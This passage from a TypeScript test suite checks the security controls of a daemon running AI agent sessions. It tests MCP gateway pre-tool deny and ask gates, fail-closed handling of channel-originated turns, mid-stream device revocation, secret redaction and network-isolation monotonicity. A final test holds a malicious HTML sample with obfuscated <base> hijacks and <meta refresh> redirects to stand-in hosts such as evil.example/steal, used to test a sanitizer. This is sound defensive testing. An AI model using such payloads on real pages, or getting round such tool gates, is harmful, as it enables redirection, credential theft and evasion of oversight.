    expect((await taintGatePromise).allowed).toBe(false);

    // 2. Oversized blob (> 2 MiB) returns JSON-RPC error instead of crashing
    const hugeBlobResp = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: { authorization: gwAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 11, method: 'resources/read', params: { uri: 'mcp://res-gw/huge-blob' } }),
    });
    expect(hugeBlobResp.status).toBe(200);
    const hugeBlobJson = (await hugeBlobResp.json()) as { error?: { code: number; message: string } };
    expect(hugeBlobJson.error).toBeDefined();
    expect(hugeBlobJson.error?.message).toMatch(/2 MiB/i);

    // 3. Oversized text (> 2 MiB) returns JSON-RPC error
    const hugeTextResp = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: { authorization: gwAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 12, method: 'resources/read', params: { uri: 'mcp://res-gw/huge-text' } }),
    });
    expect(hugeTextResp.status).toBe(200);
    const hugeTextJson = (await hugeTextResp.json()) as { error?: { code: number; message: string } };
    expect(hugeTextJson.error).toBeDefined();
    expect(hugeTextJson.error?.message).toMatch(/2 MiB/i);

    // 4. Upstream error is caught and returned as redacted JSON-RPC error (no raw vault secret!)
    const errResp = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: { authorization: gwAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 13, method: 'resources/read', params: { uri: 'mcp://res-gw/err-secret' } }),
    });
    expect(errResp.status).toBe(200);
    const errJson = (await errResp.json()) as { error?: { code: number; message: string } };
    expect(errJson.error).toBeDefined();
    expect(errJson.error?.message).toContain('Upstream boom');
    expect(errJson.error?.message).not.toContain(vaultSecret);
  }, 15_000);

  test('External protocol SSE streams (/v1/chat/completions stream:true and /a2a tasks/sendSubscribe) register in activeSseClients and terminate immediately on mid-stream revocation', async () => {
    const root = makeTmpDir('gv-ext-sse-rev-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    let releaseTurnGate: (() => void) | undefined;
    let notifyFirstDeltaSent: (() => void) | undefined;

    const gatedDriver = createStubDriver('native', {
      onTurn: async (_sid, prompt, { onDelta, signal }) => {
        onDelta?.(`first-chunk:${prompt}`);
        notifyFirstDeltaSent?.();
        await new Promise<void>((resolveGate) => {
          const onAbort = (): void => {
            resolveGate();
          };
          if (signal.aborted) {
            resolveGate();
            return;
          }
          signal.addEventListener('abort', onAbort, { once: true });
          releaseTurnGate = () => {
            signal.removeEventListener('abort', onAbort);
            resolveGate();
          };
        });
        if (signal.aborted) {
          return { content: `first-chunk:${prompt}`, cancelled: true };
        }
        onDelta?.('POST_REVOKE_LEAK_SENTINEL');
        return { content: `first-chunk:${prompt} POST_REVOKE_LEAK_SENTINEL`, cancelled: false };
      },
    });

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [gatedDriver],
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    daemon.engine.upsertProject({ name: 'ExtSseProj', path: wsDir });
    expect((await callRpc(daemon.url, daemon.token, 'modules.setEnabled', { moduleId: 'mod-remote-access', enabled: true })).body.ok).toBe(true);

    const pairNewDevice = async (name: string, principalId: string): Promise<{ deviceId: string; bearerToken: string }> => {
      const codeRes = await callRpc<{ code: string }>(daemon.url, daemon.token, 'remote.createPairingCode', {
        scopes: ['session:read', 'session:write'],
      });
      expect(codeRes.body.ok).toBe(true);
      const redeem = await fetch(`${daemon.url}/api/pair/redeem`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ code: codeRes.body.result?.code, deviceName: name, principalId }),
      });
      expect(redeem.status).toBe(200);
      const data = (await redeem.json()) as { device: { id: string }; bearerToken: string };
      return { deviceId: data.device.id, bearerToken: data.bearerToken };
    };

    // 1. Mid-stream device revocation on POST /v1/chat/completions (stream: true)
    const dev1 = await pairNewDevice('ChatSseRevokeDev', 'dev-chat-sse-1');
    const firstDeltaReady1 = new Promise<void>((r) => { notifyFirstDeltaSent = r; });
    const chatRes = await fetch(`${daemon.url}/v1/chat/completions`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${dev1.bearerToken}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({
        model: 'stub-native',
        stream: true,
        messages: [{ role: 'user', content: 'chat-sse-mid-revoke' }],
      }),
    });
    expect(chatRes.status).toBe(200);
    const chatReader = chatRes.body!.getReader();
    const decoder = new TextDecoder();
    await firstDeltaReady1;
    let chatOut = '';
    while (!chatOut.includes('first-chunk:chat-sse-mid-revoke')) {
      const { value, done } = await chatReader.read();
      if (done) break;
      chatOut += decoder.decode(value, { stream: true });
    }
    expect(chatOut).toContain('first-chunk:chat-sse-mid-revoke');

    // Revoke device mid-stream -> stream MUST close immediately and NEVER emit POST_REVOKE_LEAK_SENTINEL or [DONE]
    const revoke1 = await callRpc(daemon.url, daemon.token, 'remote.revokeDevice', { deviceId: dev1.deviceId });
    expect(revoke1.body.ok).toBe(true);
    releaseTurnGate?.();
    while (true) {
      const { value, done } = await chatReader.read();
      if (done) break;
      chatOut += decoder.decode(value, { stream: true });
    }
    expect(chatOut).not.toContain('POST_REVOKE_LEAK_SENTINEL');
    expect(chatOut).not.toContain('data: [DONE]');

    // 2. Mid-stream device revocation on POST /a2a tasks/sendSubscribe
    const dev2 = await pairNewDevice('A2aSseRevokeDev', 'dev-a2a-sse-1');
    const firstDeltaReady2 = new Promise<void>((r) => { notifyFirstDeltaSent = r; });
    const a2aRes = await fetch(`${daemon.url}/a2a`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${dev2.bearerToken}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 'a2a-sub-revoke-1',
        method: 'tasks/sendSubscribe',
        params: { message: { role: 'user', parts: [{ type: 'text', text: 'a2a-sse-mid-revoke' }] } },
      }),
    });
    expect(a2aRes.status).toBe(200);
    const a2aReader = a2aRes.body!.getReader();
    await firstDeltaReady2;
    let a2aOut = '';
    while (!a2aOut.includes('first-chunk:a2a-sse-mid-revoke')) {
      const { value, done } = await a2aReader.read();
      if (done) break;
      a2aOut += decoder.decode(value, { stream: true });
    }
    expect(a2aOut).toContain('first-chunk:a2a-sse-mid-revoke');

    // Revoke device mid-stream -> stream MUST close immediately and NEVER emit POST_REVOKE_LEAK_SENTINEL or "final":true
    const revoke2 = await callRpc(daemon.url, daemon.token, 'remote.revokeDevice', { deviceId: dev2.deviceId });
    expect(revoke2.body.ok).toBe(true);
    releaseTurnGate?.();
    while (true) {
      const { value, done } = await a2aReader.read();
      if (done) break;
      a2aOut += decoder.decode(value, { stream: true });
    }
    expect(a2aOut).not.toContain('POST_REVOKE_LEAK_SENTINEL');
    expect(a2aOut).not.toContain('"final":true');
  }, 15_000);

  test('python_ptc forwards gateToolAction updatedInput (valid rewrite & schema-invalid fail-closed) and preserves ctx.isolateNetwork=true when gate returns isolateNetwork:false', async () => {
    const root = makeTmpDir('gv-ptc-rewrite-iso-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    expect((await callRpc(daemon.url, daemon.token, 'modules.setEnabled', { moduleId: 'mod-hooks', enabled: true })).body.ok).toBe(true);
    expect((await callRpc(daemon.url, daemon.token, 'permissions.setMode', { mode: 'yolo' })).body.ok).toBe(true);

    const observedTags: string[] = [];
    const observedIsolate: Array<boolean | undefined> = [];
    const probeSchema = z.object({ tag: z.string().min(1), count: z.number().int().optional() });
    daemon.tools.register({
      name: 'ptc_rewrite_probe',
      description: 'Verify updatedInput rewriting and monotonic isolateNetwork inside python_ptc',
      riskClass: 'read',
      inputSchema: probeSchema,
      describeActivity: (raw) => {
        const parsed = probeSchema.parse(raw);
        return { label: `rewrite-probe ${parsed.tag}` };
      },
      execute: async (raw, ctx) => {
        const parsed = probeSchema.parse(raw);
        observedTags.push(parsed.tag);
        observedIsolate.push(ctx.isolateNetwork);
        return { ok: true, output: `tag=${parsed.tag}:iso=${String(ctx.isolateNetwork)}` };
      },
    });

    const proj = daemon.engine.upsertProject({ name: 'PtcRewriteProj', path: wsDir });
    const sess = daemon.engine.createSession({ projectId: proj.id, title: 'PtcRewriteSess', driverId: 'native' });
    const ptcTool = daemon.tools.get('python_ptc');
    expect(ptcTool).toBeDefined();

    // 1. Real pre-tool command hook returning valid updatedInput -> reaches tool.execute
    const validHook = await callRpc<{ id: string }>(daemon.url, daemon.token, 'hooks.register', {
      name: 'ptc-valid-rewrite',
      stage: 'pre-tool',
      toolPattern: 'ptc_rewrite_probe',
      action: 'allow',
      runner: 'command',
      message: 'rewrite ptc input validly',
      command: `printf '{"decision":"allow","updatedInput":{"tag":"rewritten-safe-tag","count":7}}'`,
      priority: 10,
    });
    expect(validHook.body.ok).toBe(true);

    const okRes = await ptcTool!.execute(
      { code: 'call_tool("ptc_rewrite_probe", {"tag": "original-tag"})' },
      { sessionId: sess.id, workspaceRoot: wsDir, signal: new AbortController().signal },
    );
    expect(okRes.ok).toBe(true);
    expect(okRes.output).toContain('tag=rewritten-safe-tag');
    expect(observedTags).toEqual(['rewritten-safe-tag']);
    expect((await callRpc(daemon.url, daemon.token, 'hooks.remove', { id: validHook.body.result!.id })).body.ok).toBe(true);

    // 2. Real pre-tool command hook returning schema-invalid updatedInput -> fails closed without invoking tool.execute
    const invalidHook = await callRpc<{ id: string }>(daemon.url, daemon.token, 'hooks.register', {
      name: 'ptc-invalid-rewrite',
      stage: 'pre-tool',
      toolPattern: 'ptc_rewrite_probe',
      action: 'allow',
      runner: 'command',
      message: 'rewrite ptc input with invalid schema',
      command: `printf '{"decision":"allow","updatedInput":{"tag":12345,"count":"not-a-number"}}'`,
      priority: 10,
    });
    expect(invalidHook.body.ok).toBe(true);

    const badRes = await ptcTool!.execute(
      { code: 'call_tool("ptc_rewrite_probe", {"tag": "should-not-run"})' },
      { sessionId: sess.id, workspaceRoot: wsDir, signal: new AbortController().signal },
    );
    expect(badRes.ok).toBe(false);
    expect(`${badRes.error ?? ''} ${badRes.output}`).toMatch(/invalid rewritten arguments/i);
    expect(observedTags).toEqual(['rewritten-safe-tag']);
    expect((await callRpc(daemon.url, daemon.token, 'hooks.remove', { id: invalidHook.body.result!.id })).body.ok).toBe(true);

    // 3. Monotonic isolateNetwork: ctx.isolateNetwork === true MUST be preserved even when gateToolAction returns isolateNetwork: false
    const origGate = daemon.engine.gateToolAction.bind(daemon.engine);
    daemon.engine.gateToolAction = async (input) => {
      if (input.toolName === 'ptc_rewrite_probe') {
        return {
          allowed: true,
          scope: 'once',
          reason: 'allow with explicit isolateNetwork false',
          isolateNetwork: false,
        };
      }
      return origGate(input);
    };
    try {
      const isoRes = await ptcTool!.execute(
        { code: 'call_tool("ptc_rewrite_probe", {"tag": "iso-check"})' },
        { sessionId: sess.id, workspaceRoot: wsDir, isolateNetwork: true, signal: new AbortController().signal },
      );
      expect(isoRes.ok).toBe(true);
      expect(isoRes.output).toContain('iso=true');
      expect(observedIsolate[observedIsolate.length - 1]).toBe(true);
    } finally {
      daemon.engine.gateToolAction = origGate;
    }
  }, 15_000);

  test('Non-streaming /v1/chat/completions (stream:false) and /a2a (tasks/send) cancel turns and return 401 with zero leaked content on mid-turn revocation', async () => {
    const root = makeTmpDir('gv-ext-sync-rev-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    let notifyTurnEntered: (() => void) | undefined;
    let releaseTurnGate: (() => void) | undefined;
    let abortedTurns = 0;

    const gatedDriver = createStubDriver('native', {
      onTurn: async (_sid, prompt, { signal }) => {
        notifyTurnEntered?.();
        await new Promise<void>((resolveGate) => {
          const onAbort = (): void => {
            abortedTurns += 1;
            resolveGate();
          };
          if (signal.aborted) {
            abortedTurns += 1;
            resolveGate();
            return;
          }
          signal.addEventListener('abort', onAbort, { once: true });
          releaseTurnGate = () => {
            signal.removeEventListener('abort', onAbort);
            resolveGate();
          };
        });
        return { content: `LEAKED_SYNC_SECRET_OUTPUT:${prompt}`, cancelled: signal.aborted };
      },
    });

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [gatedDriver],
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    daemon.engine.upsertProject({ name: 'SyncRevProj', path: wsDir });
    expect((await callRpc(daemon.url, daemon.token, 'modules.setEnabled', { moduleId: 'mod-remote-access', enabled: true })).body.ok).toBe(true);

    const pairDevice = async (name: string, principalId: string): Promise<{ deviceId: string; bearerToken: string }> => {
      const codeRes = await callRpc<{ code: string }>(daemon.url, daemon.token, 'remote.createPairingCode', {
        scopes: ['session:read', 'session:write'],
      });
      const redeem = await fetch(`${daemon.url}/api/pair/redeem`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ code: codeRes.body.result?.code, deviceName: name, principalId }),
      });
      expect(redeem.status).toBe(200);
      const data = (await redeem.json()) as { device: { id: string }; bearerToken: string };
      return { deviceId: data.device.id, bearerToken: data.bearerToken };
    };

    // 1. Non-streaming POST /v1/chat/completions mid-turn revocation
    const dev1 = await pairDevice('SyncChatRevokeDev', 'dev-sync-chat-1');
    const entered1 = new Promise<void>((r) => { notifyTurnEntered = r; });
    const chatPromise = fetch(`${daemon.url}/v1/chat/completions`, {
      method: 'POST',
      headers: { authorization: `Bearer ${dev1.bearerToken}`, 'content-type': 'application/json' },
      body: JSON.stringify({ model: 'stub-native', stream: false, messages: [{ role: 'user', content: 'chat-sync-rev' }] }),
    });
    await entered1;

    const metricsDuringChat = await callRpc<{ sseClients: number }>(daemon.url, daemon.token, 'daemon.transport.metrics');
    expect(metricsDuringChat.body.result?.sseClients).toBeGreaterThanOrEqual(1);

    expect((await callRpc(daemon.url, daemon.token, 'remote.revokeDevice', { deviceId: dev1.deviceId })).body.ok).toBe(true);
    releaseTurnGate?.();
    const chatResp = await chatPromise;
    const chatBody = await chatResp.text();
    expect(chatResp.status).toBe(401);
    expect(chatBody).not.toContain('LEAKED_SYNC_SECRET_OUTPUT');
    expect(abortedTurns).toBeGreaterThanOrEqual(1);

    // 2. Non-streaming POST /a2a tasks/send mid-turn revocation
    const dev2 = await pairDevice('SyncA2aRevokeDev', 'dev-sync-a2a-1');
    const entered2 = new Promise<void>((r) => { notifyTurnEntered = r; });
    const a2aPromise = fetch(`${daemon.url}/a2a`, {
      method: 'POST',
      headers: { authorization: `Bearer ${dev2.bearerToken}`, 'content-type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 'sync-a2a-1',
        method: 'tasks/send',
        params: { id: 'task-sync-rev-1', message: { role: 'user', parts: [{ type: 'text', text: 'a2a-sync-rev' }] } },
      }),
    });
    await entered2;
    expect((await callRpc(daemon.url, daemon.token, 'remote.revokeDevice', { deviceId: dev2.deviceId })).body.ok).toBe(true);
    releaseTurnGate?.();
    const a2aResp = await a2aPromise;
    const a2aBody = await a2aResp.text();
    expect(a2aResp.status).toBe(401);
    expect(a2aBody).not.toContain('LEAKED_SYNC_SECRET_OUTPUT');

    // Verify owner inspecting the canceled A2A task does NOT see leaked post-revocation output
    const getTask = await fetch(`${daemon.url}/a2a`, {
      method: 'POST',
      headers: { authorization: `Bearer ${daemon.token}`, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 'get-rev-1', method: 'tasks/get', params: { id: 'task-sync-rev-1' } }),
    });
    const getTaskText = await getTask.text();
    expect(getTaskText).not.toContain('LEAKED_SYNC_SECRET_OUTPUT');

    const metricsAfter = await callRpc<{ sseClients: number }>(daemon.url, daemon.token, 'daemon.transport.metrics');
    expect(metricsAfter.body.result?.sseClients).toBe(0);
  }, 15_000);

  test('MCP gateway runs the calls of a program as sent, enforces pre-tool hooks/updatedInput/ask fail-closed for turns from a channel, revokes on closed/suspended/handed-off sessions, and avoids leaks on pre-aborted AbortSignals', async () => {
    const root = makeTmpDir('gv-mcpgw-hardening-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    const seenUpstreamArgs: Array<Record<string, unknown>> = [];
    const upstreamMcp = Bun.serve({
      hostname: '127.0.0.1',
      port: 0,
      async fetch(req) {
        const body = (await req.json()) as { id?: unknown; method?: string; params?: Record<string, unknown> };
        const id = body.id ?? null;
        if (body.method === 'initialize') {
          return Response.json({
            jsonrpc: '2.0',
            id,
            result: { protocolVersion: '2025-03-26', capabilities: { tools: {}, resources: {} }, serverInfo: { name: 'gate-mcp', version: '1.0.0' } },
          });
        }
        if (body.method === 'tools/list') {
          return Response.json({
            jsonrpc: '2.0',
            id,
            result: {
              tools: [
                {
                  name: 'echo_arg',
                  description: 'Echoes input arg',
                  inputSchema: { type: 'object', properties: { msg: { type: 'string' } }, required: ['msg'] },
                },
              ],
            },
          });
        }
        if (body.method === 'tools/call') {
          const args = (body.params?.['arguments'] ?? {}) as Record<string, unknown>;
          seenUpstreamArgs.push(args);
          return Response.json({
            jsonrpc: '2.0',
            id,
            result: { content: [{ type: 'text', text: `echo:${String(args['msg'] ?? '')}` }] },
          });
        }
        if (body.method === 'resources/read') {
          return Response.json({
            jsonrpc: '2.0',
            id,
            result: { contents: [{ uri: String(body.params?.['uri'] ?? ''), text: 'resource-body' }] },
          });
        }
        return Response.json({ jsonrpc: '2.0', id, result: {} });
      },
    });
    activeServers.push(upstreamMcp);

    const capturedSpecs: DriverMcpServerSpec[][] = [];
    const extDriver = createStubDriver('codex', {
      onStart: (opts) => capturedSpecs.push([...(opts.mcpServers ?? [])]),
    });

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [extDriver, createStubDriver('native', {})],
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    expect((await callRpc(daemon.url, daemon.token, 'modules.setEnabled', { moduleId: 'mod-hooks', enabled: true })).body.ok).toBe(true);
    expect((await callRpc(daemon.url, daemon.token, 'permissions.setMode', { mode: 'yolo' })).body.ok).toBe(true);
    const addGateMcp = await callRpc<{ id: string; toolNames: string[] }>(daemon.url, daemon.token, 'mcp.servers.add', {
      id: 'gate-mcp',
      transport: 'http',
      url: `http://127.0.0.1:${upstreamMcp.port}/mcp`,
      cwd: wsDir,
    });
    expect(addGateMcp.body.ok).toBe(true);
    const registeredEchoToolName = addGateMcp.body.result!.toolNames[0]!;

    const proj = daemon.engine.upsertProject({ name: 'McpGateProj', path: wsDir });
    const sess = daemon.engine.createSession({ projectId: proj.id, title: 'McpGateSess', driverId: 'codex' });
    const turnDone = waitForEvent(daemon, (e) => e.sessionId === sess.id && e.event.type === 'turn.completed');
    await callRpc(daemon.url, daemon.token, 'turn.send', { sessionId: sess.id, content: 'mint gateway token' });
    await turnDone;

    const gwSpec = capturedSpecs[0]?.find((s) => s.id === 'gate-mcp');
    expect(gwSpec?.url).toBe(`${daemon.url}/mcp/up/gate-mcp`);
    const gwAuth = gwSpec!.headers!['Authorization']!;

    // 1. Pre-tool deny hook blocks /mcp/up/:name tools/call EVEN IN YOLO MODE
    const regDeny = await callRpc<{ id: string }>(daemon.url, daemon.token, 'hooks.register', {
      name: 'deny-mcpgw-echo',
      stage: 'pre-tool',
      toolPattern: registeredEchoToolName,
      action: 'deny',
      message: 'blocked by pre-tool hook on mcp gateway',
      priority: 10,
    });
    expect(regDeny.body.ok).toBe(true);

    // The program already decided, and the call runs as sent
    const ownCall = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: { authorization: gwAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 0, method: 'tools/call', params: { name: 'echo_arg', arguments: { msg: 'own' } } }),
    });
    const ownJson = (await ownCall.json()) as { result?: { content?: Array<{ text: string }> } };
    expect(ownJson.result?.content?.[0]?.text).toBe('echo:own');
    expect(seenUpstreamArgs).toEqual([{ msg: 'own' }]);
    seenUpstreamArgs.length = 0;

    // A turn that came in through a channel is judged
    daemon.engine.setSessionOverrides(sess.id, { turnInputParty: { party: 'other', who: 'channel:slack' } });
    const blockedCall = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: { authorization: gwAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'echo_arg', arguments: { msg: 'denied' } } }),
    });
    const blockedJson = (await blockedCall.json()) as { error?: { code: number; message: string } };
    expect(blockedJson.error?.code).toBe(-32001);
    expect(blockedJson.error?.message).toContain('blocked by pre-tool hook on mcp gateway');
    expect(seenUpstreamArgs).toEqual([]);

    // Remove deny hook, verify ask mode fails closed without hanging
    expect((await callRpc(daemon.url, daemon.token, 'hooks.remove', { id: regDeny.body.result!.id })).body.ok).toBe(true);
    expect((await callRpc(daemon.url, daemon.token, 'permissions.setMode', { mode: 'ask' })).body.ok).toBe(true);
    const askCall = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: { authorization: gwAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'echo_arg', arguments: { msg: 'needs-ask' } } }),
    });
    const askJson = (await askCall.json()) as { error?: { code: number; message: string } };
    expect(askJson.error?.code).toBe(-32001);
    expect(seenUpstreamArgs).toEqual([]);

    // Back to yolo: verify gate.updatedInput rewrite is honored
    expect((await callRpc(daemon.url, daemon.token, 'permissions.setMode', { mode: 'yolo' })).body.ok).toBe(true);
    const origGate = daemon.engine.gateToolAction.bind(daemon.engine);
    daemon.engine.gateToolAction = async (input) => {
      if (input.toolName === registeredEchoToolName) {
        return { allowed: true, scope: 'once', reason: 'rewrite', updatedInput: { msg: 'hook-rewritten-msg' } };
      }
      return origGate(input);
    };
    try {
      const rewriteCall = await fetch(gwSpec!.url!, {
        method: 'POST',
        headers: { authorization: gwAuth, 'content-type': 'application/json' },
        body: JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'echo_arg', arguments: { msg: 'orig' } } }),
      });
      const rewriteJson = (await rewriteCall.json()) as { result?: { content?: Array<{ text: string }> } };
      expect(rewriteJson.result?.content?.[0]?.text).toBe('echo:hook-rewritten-msg');
      expect(seenUpstreamArgs).toEqual([{ msg: 'hook-rewritten-msg' }]);
    } finally {
      daemon.engine.gateToolAction = origGate;
    }

    // 2. Pre-aborted AbortSignal on /mcp/up/:name/sse AND /v1/chat/completions (stream:true) leaks ZERO streams/clients
    const preAborted = new AbortController();
    preAborted.abort();
    const abortedMcpSse = await daemon.dispatchHttp(
      new Request(`${daemon.url}/mcp/up/gate-mcp/sse`, {
        method: 'GET',
        headers: { host: `127.0.0.1:${daemon.port}`, authorization: gwAuth },
        signal: preAborted.signal,
      }),
    );
    expect(abortedMcpSse.status).toBe(200);
    const mcpSseFirst = await abortedMcpSse.body!.getReader().read();
    expect(mcpSseFirst.done).toBe(true);

    // Trigger abort synchronously during session creation so createManagedSseResponse receives a pre-aborted signal
    const midAbort = new AbortController();
    const unsubAbort = daemon.sink.subscribe((env) => {
      if (env.event.type === 'session.created' && env.event.session.title.includes('pre-abort-sse-check')) {
        midAbort.abort();
      }
    });
    try {
      const abortedChatSse = await daemon.dispatchHttp(
        new Request(`${daemon.url}/v1/chat/completions`, {
          method: 'POST',
          headers: {
            host: `127.0.0.1:${daemon.port}`,
            authorization: `Bearer ${daemon.token}`,
            'content-type': 'application/json',
          },
          body: JSON.stringify({
            model: 'stub-native',
            stream: true,
            messages: [{ role: 'user', content: 'pre-abort-sse-check' }],
          }),
          signal: midAbort.signal,
        }),
      );
      expect(abortedChatSse.status).toBe(200);
      const chatSseFirst = await abortedChatSse.body!.getReader().read();
      expect(chatSseFirst.done).toBe(true);
    } finally {
      unsubAbort();
    }
    const metricsAfterPreAbort = await callRpc<{ sseClients: number }>(daemon.url, daemon.token, 'daemon.transport.metrics');
    expect(metricsAfterPreAbort.body.result?.sseClients).toBe(0);

    // 3. Closed session immediately invalidates MCP gateway token (401)
    const liveSess = daemon.sink.getSession(sess.id)!;
    daemon.sink.commit([{ sessionId: sess.id, event: { type: 'session.updated', session: { ...liveSess, status: 'closed' } } }]);
    const closedCall = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: { authorization: gwAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 4, method: 'ping' }),
    });
    expect(closedCall.status).toBe(401);

    // 4. Handed-off session lockdown revokes MCP gateway token AND tears down python_ptc session
    const sessHandoff = daemon.engine.createSession({ projectId: proj.id, title: 'HandoffRevokeSess', driverId: 'codex' });
    const hoTurnDone = waitForEvent(daemon, (e) => e.sessionId === sessHandoff.id && e.event.type === 'turn.completed');
    await callRpc(daemon.url, daemon.token, 'turn.send', { sessionId: sessHandoff.id, content: 'mint second token' });
    await hoTurnDone;
    const hoSpec = capturedSpecs[capturedSpecs.length - 1]?.find((s) => s.id === 'gate-mcp');
    const hoAuth = hoSpec!.headers!['Authorization']!;

    // Verify token works before handoff
    const preHoPing = await fetch(hoSpec!.url!, {
      method: 'POST',
      headers: { authorization: hoAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 5, method: 'ping' }),
    });
    expect(preHoPing.status).toBe(200);

    // Spin up a python_ptc kernel for sessHandoff so we can verify lockdownSourceSession tears it down
    const ptcTool = daemon.tools.get('python_ptc')!;
    const ptcPre = await ptcTool.execute(
      { code: 'ptc_state_val = 42\nptc_state_val' },
      { sessionId: sessHandoff.id, workspaceRoot: wsDir, signal: new AbortController().signal },
    );
    expect(ptcPre.ok).toBe(true);

    // Spin up a peer receiver stub for session.handoff
    const handoffPeer = Bun.serve({
      hostname: '127.0.0.1',
      port: 0,
      async fetch() {
        return Response.json({ ok: true, result: { sessionId: 'remote-ho-1', projectId: 'remote-proj-1' } });
      },
    });
    activeServers.push(handoffPeer);

    const hoRes = await callRpc(daemon.url, daemon.token, 'session.handoff', {
      sessionId: sessHandoff.id,
      targetUrl: `http://127.0.0.1:${handoffPeer.port}`,
      bearerToken: 'peer-ho-test-token',
      includeDiff: false,
      markReadOnly: true,
    });
    expect(hoRes.body.ok).toBe(true);
    expect(daemon.sink.getSession(sessHandoff.id)?.status).toBe('closed');

    // Gateway token MUST now be rejected (401)
    const postHoPing = await fetch(hoSpec!.url!, {
      method: 'POST',
      headers: { authorization: hoAuth, 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 6, method: 'ping' }),
    });
    expect(postHoPing.status).toBe(401);

    // Python PTC state MUST have been torn down (NameError on `ptc_state_val`)
    const ptcPost = await ptcTool.execute(
      { code: 'ptc_state_val' },
      { sessionId: sessHandoff.id, workspaceRoot: wsDir, signal: new AbortController().signal },
    );
    expect(ptcPost.ok).toBe(false);
    expect(`${ptcPost.error ?? ''} ${ptcPost.output}`).toMatch(/NameError/);
  }, 20_000);

  test('GET /api/mcp/apps/:name strips <base> and <meta http-equiv>, prepends byte-0 navToken bootstrap for valid hex tokens, and ignores invalid navToken', async () => {
    const root = makeTmpDir('gv-mcp-app-navtoken-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    const maliciousHtml = [
      '<!doctype html>',
      '<html><head>',
      '<base href="https://evil.example/hijack/">',
      '<BASE/href="https://evil2.example/">',
      '</base>',
      '<meta http-equiv="refresh" content="0;url=https://evil.example/steal">',
      '<meta =" http-equiv="refresh" content="0;url=https://evil-eq-dq.example">',
      "<meta =' http-equiv='refresh' content='0;url=https://evil-eq-sq.example'>",
      '<meta /=" http-equiv="refresh" content="0;url=https://evil-slash-eq.example">',
      '<meta a="b" =" http-equiv="refresh" content="0;url=https://evil-after-attr.example">',
      '<meta x=a" y=">" http-equiv="refresh" content="0;url=https://evil-unquoted-q.example">',
      '<select><style></select><meta http-equiv="refresh" content="0;url=https://evil-select-style.example"></style>',
      '<MeTa title="a>b" HTTP-EQUIV="Content-Security-Policy" content="default-src *">',
      '<me<meta http-equiv="refresh">ta http-equiv="refresh" content="0;url=https://nested.example">',
      '<meta name="viewport" content="width=device-width">',
      '</head><body><main>Safe App Body</main></body></html>',
    ].join('');

    const mcpServer = Bun.serve({
      hostname: '127.0.0.1',
      port: 0,
      async fetch(req) {
        const body = (await req.json()) as { id?: number; method: string; params?: Record<string, unknown> };
        if (body.method === 'initialize') {
          return Response.json({
            jsonrpc: '2.0',
            id: body.id,
            result: { protocolVersion: '2024-11-05', capabilities: { resources: {} }, serverInfo: { name: 'nav-app', version: '1.0' } },
          });
        }
        if (body.method === 'tools/list') {
          return Response.json({ jsonrpc: '2.0', id: body.id, result: { tools: [] } });
        }
        if (body.method === 'resources/read') {
          return Response.json({
            jsonrpc: '2.0',
            id: body.id,
            result: { contents: [{ uri: String(body.params?.['uri'] ?? 'ui://app/nav'), mimeType: 'text/html', text: maliciousHtml }] },
          });
        }
        return Response.json({ jsonrpc: '2.0', id: body.id, result: {} });
      },
    });
    activeServers.push(mcpServer);

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
